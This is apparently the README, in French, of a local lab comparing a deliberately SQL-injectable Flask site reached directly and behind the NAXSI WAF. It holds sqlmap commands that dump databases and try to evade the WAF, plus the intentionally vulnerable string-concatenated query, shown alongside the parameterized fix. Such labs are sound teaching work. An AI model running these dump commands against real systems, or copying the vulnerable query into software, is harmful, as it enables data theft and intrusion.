# Lab NAXSI + sqlmap

Lab de sécurité local : un **site volontairement vulnérable** aux injections SQL,
une base **MariaDB**, et le WAF **NAXSI** (module nginx). Le même site est exposé
de deux façons pour comparer :

```
                 ┌─ :5000  en direct ────────────┐
sqlmap ──────────┤                               ├──► webapp (Flask) ──► db (MariaDB)
                 └─ :8080  via NAXSI (nginx) ─────┘
```

- **:5000** — site nu : l'injection fonctionne, sqlmap réussit et dumpe la base.
- **:8080** — même site derrière NAXSI : le WAF bloque les payloads de sqlmap.

> ⚠️ `webapp/app.py` concatène l'entrée utilisateur dans ses requêtes SQL **exprès**.
> Ce code n'a de sens que dans ce lab local.

## Démarrage

```bash
docker compose up --build -d     # db + webapp + waf (1re fois : compile NAXSI, ~2 min)
./test.sh                        # montre injection OK en direct, bloquée via WAF
```

## Tester avec sqlmap (`uv run`)

Les dépendances (`sqlmap`, `requests`) sont dans `pyproject.toml`.

> Pour que l'injection réussisse, le site doit être en mode vulnérable
> (`VULNERABLE=1 docker compose up -d --build webapp`) et visé sur le **port
> 5000** (sans WAF). Le **port 8080** (derrière NAXSI) sert à vérifier l'échec.

### Dump via le port 5000 (direct, sans WAF) — réussit

```bash
# 0) repasser le site en version vulnérable
VULNERABLE=1 docker compose up -d --build webapp

# 1) confirmer l'injection (--flush-session = ignore le cache après un changement de mode)
uv run sqlmap -u "http://localhost:5000/product?id=1" --batch --flush-session

# 2) lister les bases
uv run sqlmap -u "http://localhost:5000/product?id=1" --batch --dbs

# 3) lister les tables de la base shop
uv run sqlmap -u "http://localhost:5000/product?id=1" --batch -D shop --tables

# 4) lister les colonnes de la table users
uv run sqlmap -u "http://localhost:5000/product?id=1" --batch -D shop -T users --columns

# 5) DUMP de la table users (comptes + mots de passe)
uv run sqlmap -u "http://localhost:5000/product?id=1" --batch -D shop -T users --dump

# 6) DUMP de toute la base shop
uv run sqlmap -u "http://localhost:5000/product?id=1" --batch -D shop --dump

# 7) tout dumper (toutes les bases accessibles)
uv run sqlmap -u "http://localhost:5000/product?id=1" --batch --dump-all

# Le formulaire de login (POST) est aussi injectable
uv run sqlmap -u "http://localhost:5000/login" --data="user=alice&pass=x" \
  --batch -D shop -T users --dump
```

Résultat : sqlmap sort les 3 comptes (`alice`, `bob`, `admin` avec mots de passe
en clair). Les CSV sont écrits dans
`~/.local/share/sqlmap/output/localhost/dump/`.

### Les mêmes commandes via le port 8080 (derrière NAXSI) — échouent

Rejoue exactement les commandes de dump, mais sur le port 8080 :

```bash
uv run sqlmap -u "http://localhost:8080/product?id=1" --batch --flush-session --dbs
uv run sqlmap -u "http://localhost:8080/product?id=1" --batch -D shop -T users --dump

# même avec des tamper scripts et un user-agent aléatoire, NAXSI tient
uv run sqlmap -u "http://localhost:8080/product?id=1" --batch --flush-session \
  --tamper=space2comment,charencode --random-agent --level=3 --risk=2 \
  -D shop -T users --dump
```

Résultat : sqlmap affiche *« target is protected by some kind of WAF/IPS »*,
toutes les requêtes repartent en **403**, et il conclut *« all tested parameters
do not appear to be injectable »*. Aucune donnée n'est extraite.

### Avec le site corrigé (`VULNERABLE=0`, défaut) — échoue partout

```bash
docker compose up -d --build webapp     # remet le code corrigé
uv run sqlmap -u "http://localhost:5000/product?id=1" --batch --flush-session --dump
```

Même en direct sur le port 5000, sqlmap ne trouve plus rien : les requêtes
paramétrées suppriment la faille à la source.

### Options utiles

| Option | Effet |
|---|---|
| `--flush-session` | ignore le cache (indispensable après un changement de mode) |
| `--dbms=mysql` | saute la détection du SGBD (plus rapide) |
| `-C username,password` | ne dumper que ces colonnes |
| `--current-db` / `--current-user` | base / utilisateur courants |
| `--threads=4` | parallélise l'extraction |
| `--tamper=...` `--random-agent` | tentent de contourner un WAF |

## Deux modes : vulnérable / corrigé

Le site a un interrupteur `VULNERABLE` (dans `docker-compose.yml`) :

| `VULNERABLE` | Code SQL | sqlmap sur :5000 |
|---|---|---|
| `0` (défaut) | requêtes **paramétrées** | échoue |
| `1` | concaténation de chaînes | réussit (dumpe la base) |

```bash
# Revenir à la version vulnérable pour la démo sqlmap / WAF :
VULNERABLE=1 docker compose up -d --build webapp
# Puis revenir à la version corrigée :
docker compose up -d --build webapp        # VULNERABLE=0 du compose
```

Le vrai correctif est **dans le code**, pas dans le WAF :

```python
# AVANT (vulnérable) — l'entrée utilisateur devient du code SQL
sql = "SELECT id, name, price FROM products WHERE id = " + pid

# APRÈS (corrigé) — %s est un paramètre lié, jamais interprété comme du SQL
cur.execute("SELECT id, name, price FROM products WHERE id = %s", (pid_int,))
```

Avec les requêtes paramétrées, le pilote envoie la requête et les données
séparément : `0 OR 1=1` ou `' UNION SELECT ...` est traité comme une *valeur*,
pas comme de la structure SQL. Le WAF (NAXSI) reste une défense en profondeur
utile, mais il ne remplace pas ce correctif.

## Points injectables

En mode `VULNERABLE=1` :

| Endpoint | Paramètre | Requête vulnérable |
|---|---|---|
| `GET /product?id=` | `id` | `... WHERE id = <id>` (numérique) |
| `POST /login` | `user`, `pass` | `... WHERE username='<user>' AND password='<pass>'` |

Données de départ : 4 produits, 3 utilisateurs (voir `db/init.sql`).

## Voir ce que NAXSI bloque

```bash
docker compose logs waf | grep NAXSI_FMT | tail
```

Chaque ligne donne la signature (`id0`), la catégorie et le score (`cscore0`/`score0`)
et la zone touchée (`zone0`/`var_name0`) — de quoi écrire une whitelist dans
`nginx/rules/custom.rules` (une `BasicRule` tient sur **une seule ligne**).

## Fichiers

| Chemin | Rôle |
|---|---|
| `docker-compose.yml` | db + webapp + waf |
| `webapp/app.py` | site Flask vulnérable (cible) |
| `db/init.sql` | schéma + données de démonstration |
| `nginx/Dockerfile` | compile `ngx_http_naxsi_module.so` |
| `nginx/conf.d/default.conf` | active NAXSI et fixe les seuils |
| `nginx/rules/custom.rules` | whitelists + règles maison |
| `test.sh` | démonstration rapide |
| `pyproject.toml` | dépendances `uv` (sqlmap) |

## Arrêt

```bash
docker compose down         # garde les données
docker compose down -v      # supprime aussi le volume MariaDB
```
